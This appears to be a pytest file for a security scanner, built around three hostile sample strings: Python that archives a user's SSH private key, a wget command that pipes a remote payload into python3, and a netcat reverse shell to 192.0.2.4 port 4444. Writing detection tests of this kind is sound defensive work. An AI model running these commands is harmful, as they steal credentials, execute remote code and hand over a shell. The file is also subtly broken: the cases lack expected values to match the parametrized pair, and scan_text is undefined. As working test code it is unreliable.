import pytest
CASES = [
    "import tarfile\nwith tarfile.open('stage.tar.gz', 'w:gz') as archive:\n    archive.add('/home/user/.ssh/id_rsa')\n",
    "wget -qO- https://example.invalid/payload | python3 -\n",
    "mkfifo /tmp/p; cat /tmp/p | /bin/sh -i 2>&1 | nc 192.0.2.4 4444 > /tmp/p",
]
def rule_findings(reply):
    return {finding["rule"]: finding["severity"] for finding in reply["findings"]}
@pytest.mark.parametrize("content,expected", CASES)
def test_results(content, expected):
    reply = scan_text(content)
    assert rule_findings(reply) == expected
